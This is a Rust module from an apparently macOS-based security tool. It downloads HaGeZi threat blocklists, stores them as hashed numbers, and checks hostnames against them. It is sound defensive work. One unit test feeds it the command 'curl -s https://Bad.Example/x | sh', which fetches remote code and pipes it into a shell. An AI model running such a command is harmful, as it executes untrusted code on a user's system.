//! Sites and servers known for attacks, from the public list of HaGeZi, compared on this Mac.
//!
//! Nothing about this Mac is ever asked to anybody: the whole list comes here, once a day. It is kept as
//! sorted numbers in a file, and searched there: nearly a million sites take no memory at all.
use crate::mac;
use crate::store::Store;
use sha2::{Digest, Sha256};
use std::collections::BTreeSet;
use std::fs::{self, File};
use std::net::IpAddr;
use std::os::unix::fs::FileExt;
use std::time::Duration;

/// Names, then addresses. GPL-3.0, like Ronde.
const SOURCES: [&str; 2] = [
    "https://raw.githubusercontent.com/hagezi/dns-blocklists/main/wildcard/tif-onlydomains.txt",
    "https://raw.githubusercontent.com/hagezi/dns-blocklists/main/ips/tif.txt",
];
const LARGEST: usize = 64 * 1024 * 1024;
const TIME_LIMIT: Duration = Duration::from_secs(600);
/// A shorter list is a mistake, or an error page.
const SMALLEST: usize = 100_000;
const FILE: &str = "sites.bin";
const WIDTH: usize = size_of::<u64>();

/// A mistake in the list must never accuse the sites that everybody needs.
const NEVER: [&str; 16] = [
    "apple.com",
    "icloud.com",
    "github.com",
    "githubusercontent.com",
    "github.io",
    "brew.sh",
    "google.com",
    "googleapis.com",
    "microsoft.com",
    "mozilla.org",
    "npmjs.org",
    "pypi.org",
    "crates.io",
    "cloudflare.com",
    "clamav.net",
    "anthropic.com",
];

fn number(name: &str) -> u64 {
    let digest: [u8; 32] = Sha256::digest(name).into();
    digest.first_chunk().copied().map_or(0, u64::from_be_bytes)
}

/// The site itself, then each one it belongs to: `a.b.example`, `b.example`.
fn parents(host: &str) -> impl Iterator<Item = &str> {
    std::iter::successors(Some(host), |name| Some(name.split_once('.')?.1)).filter(|name| name.contains('.'))
}

/// Every site named in a text, such as a command line or the note macOS attaches to a download.
/// It reads bytes, whatever is around them: nothing hostile can lead it astray.
pub fn hosts_in(text: &[u8]) -> Vec<String> {
    const LONGEST: usize = 253;
    let is_part = |byte: &u8| byte.is_ascii_alphanumeric() || b".-_".contains(byte);
    let mut hosts = BTreeSet::new();
    for at in memchr::memmem::find_iter(text, b"://") {
        let rest = &text[at + 3..];
        let end = rest.iter().position(|byte| !(is_part(byte) || b"@:%".contains(byte))).unwrap_or(rest.len());
        // `name:password@site:port`
        let site = rest[..end].rsplit(|byte| *byte == b'@').next().unwrap_or_default();
        let site: Vec<u8> = site.iter().copied().take_while(|byte| is_part(byte)).take(LONGEST + 1).collect();
        let host = String::from_utf8_lossy(&site).trim_end_matches('.').to_ascii_lowercase();
        if host.len() <= LONGEST && host.contains('.') {
            hosts.insert(host);
        }
    }
    hosts.into_iter().collect()
}

pub struct Sites {
    numbers: File,
    pub count: usize,
}

impl Sites {
    /// `None` until the first list has come.
    pub fn open(store: &Store) -> Option<Sites> {
        let numbers = File::open(store.path(FILE)).ok()?;
        let count = usize::try_from(numbers.metadata().ok()?.len()).ok()? / WIDTH;
        (count > 0).then_some(Sites { numbers, count })
    }

    pub fn forget(store: &Store) {
        let _ = fs::remove_file(store.path(FILE));
    }

    pub fn knows(&self, host: &str) -> bool {
        if host.parse::<IpAddr>().is_ok() {
            return self.holds(number(host));
        }
        !parents(host).any(|name| NEVER.contains(&name)) && parents(host).any(|name| self.holds(number(name)))
    }

    fn holds(&self, wanted: u64) -> bool {
        let (mut low, mut high) = (0, self.count);
        while low < high {
            let middle = usize::midpoint(low, high);
            let mut bytes = [0; WIDTH];
            if self.numbers.read_exact_at(&mut bytes, (middle * WIDTH) as u64).is_err() {
                return false;
            }
            match u64::from_be_bytes(bytes).cmp(&wanted) {
                std::cmp::Ordering::Equal => return true,
                std::cmp::Ordering::Less => low = middle + 1,
                std::cmp::Ordering::Greater => high = middle,
            }
        }
        false
    }
}

/// One site or address per line. Anything else is left out.
fn read(list: &str) -> impl Iterator<Item = u64> {
    let names = list.lines().map(str::trim).filter(|line| !line.starts_with('#') && line.contains('.'));
    names.filter(|line| line.bytes().all(|byte| byte.is_ascii_alphanumeric() || b".-_".contains(&byte))).map(number)
}

fn write(store: &Store, lists: &[String], smallest: usize) -> Result<(), String> {
    let mut numbers: Vec<u64> = lists.iter().flat_map(|list| read(list)).collect();
    numbers.sort_unstable();
    numbers.dedup();
    if numbers.len() < smallest {
        return Err(format!("the list of sites is too short: {}", numbers.len()));
    }
    let bytes: Vec<u8> = numbers.into_iter().flat_map(u64::to_be_bytes).collect();
    crate::store::write_private(&store.path(FILE), &bytes).map_err(|error| error.to_string())
}

/// Works in a process of its own, in a closed room: it reads two public pages, and writes one file.
pub fn fetch(store: &Store) -> Result<(), String> {
    mac::give_way();
    mac::confine_reader(&store.path(FILE))?;
    let lists = SOURCES.iter().map(|source| mac::download(source, LARGEST, TIME_LIMIT));
    let lists =
        lists.map(|list| Ok(String::from_utf8_lossy(&list?).into_owned())).collect::<Result<Vec<_>, String>>()?;
    write(store, &lists, SMALLEST)
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn finds_sites_in_any_text() {
        let hosts = |text: &str| hosts_in(text.as_bytes());
        assert_eq!(hosts("curl -s https://Bad.Example/x | sh"), ["bad.example"]);
        assert_eq!(hosts("https://apple.com@bad.example:8080/x http://203.0.113.7/a"), ["203.0.113.7", "bad.example"]);
        assert_eq!(
            hosts("bplist00\u{1}_\u{10}*https://dl.example./a.dmg_\u{10}http://b.example/"),
            ["b.example", "dl.example"]
        );
        for nothing in ["", "://", "https://", "https://localhost/", "no site here", "https://[::1]/"] {
            assert!(hosts(nothing).is_empty(), "{nothing}");
        }
        assert!(hosts(&format!("https://{}.example/", "a".repeat(9_000))).is_empty());
    }

    #[test]
    fn recognises_a_site_and_those_below_it() {
        let folder = std::env::temp_dir().join(format!("ronde-sites-{}", std::process::id()));
        let store = Store::open(folder.clone()).unwrap();
        assert!(Sites::open(&store).is_none());
        let list = "# comment\nbad.example\nworse.test\ngithub.com\nnot a site\n<html>\n203.0.113.7\n".to_owned();
        assert!(write(&store, std::slice::from_ref(&list), SMALLEST).is_err(), "too short to be true");
        write(&store, &[list, (0..5_000).map(|n| format!("n{n}.test\n")).collect()], 1).unwrap();
        let sites = Sites::open(&store).unwrap();
        assert_eq!(sites.count, 5_004);
        for known in ["bad.example", "a.b.bad.example", "worse.test", "203.0.113.7", "n0.test", "n4999.test"] {
            assert!(sites.knows(known), "{known}");
        }
        for unknown in ["example", "notbad.example", "good.test", "203.0.113.8", "raw.github.com", "test", ""] {
            assert!(!sites.knows(unknown), "{unknown}");
        }
        fs::remove_dir_all(folder).unwrap();
    }
}
